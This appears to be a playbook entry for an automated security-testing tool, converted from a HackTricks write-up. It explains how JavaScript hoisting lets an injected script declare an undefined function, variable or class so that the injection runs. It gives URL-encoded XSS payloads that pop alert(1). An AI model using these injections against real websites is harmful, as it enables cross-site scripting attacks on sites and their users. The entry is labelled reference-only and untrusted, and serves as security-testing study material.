---
id: challenge-js-hoisting-f9b391
name: JS Hoisting
description: Therefore if you have scenarios where you can Inject JS code after an undeclared object is used, you could fix the syntax by declaring it (so your code gets executed instead of throwing an error):
category: web
triggers: [js hoisting, general, unknown, hoisting]
tools: []
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: shishirsub10-hacktricks-4fe535f7c05d
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# JS Hoisting

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `shishirsub10-hacktricks-4fe535f7c05d.json` (`TECH-A66336901946B45D`)
**Source validation:** `imported`

## When to use

- JS Hoisting
- general
- Unknown

## Steps

### 1. Scenarios

Therefore if you have scenarios where you can Inject JS code after an undeclared object is used, you could fix the syntax by declaring it (so your code gets executed instead of throwing an error):

```bash
// The function vulnerableFunction is not defined
vulnerableFunction('test', ''); 
// You can define it in your injection to execute JS
//Payload1: param='-alert(1)-'')%3b+function+vulnerableFunction(a,b){return+1}%3b
'-alert(1)-''); function vulnerableFunction(a,b){return 1};

//Payload2: param=test')%3bfunction+vulnerableFunction(a,b){return+1}%3balert(1)
test'); function vulnerableFunction(a,b){ return 1 };alert(1)
```

### 2. Scenarios (command 2)

Therefore if you have scenarios where you can Inject JS code after an undeclared object is used, you could fix the syntax by declaring it (so your code gets executed instead of throwing an error):

```bash
// If a variable is not defined, you could define it in the injection
// In the following example var a is not defined
function myFunction(a,b){
    return 1
};
myFunction(a, '')

//Payload: param=test')%3b+var+a+%3d+1%3b+alert(1)%3b
test'); var a = 1; alert(1);
```

### 3. Scenarios (command 3)

Therefore if you have scenarios where you can Inject JS code after an undeclared object is used, you could fix the syntax by declaring it (so your code gets executed instead of throwing an error):

```bash
// If an undeclared class is used, you cannot declare it AFTER being used
var variable = new unexploitableClass();

// But you can actually declare it as a function, being able to fix the syntax with something like:
function unexploitableClass() {
    return 1;
}
alert(1);
```

## Placeholders to review

`AFTER`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
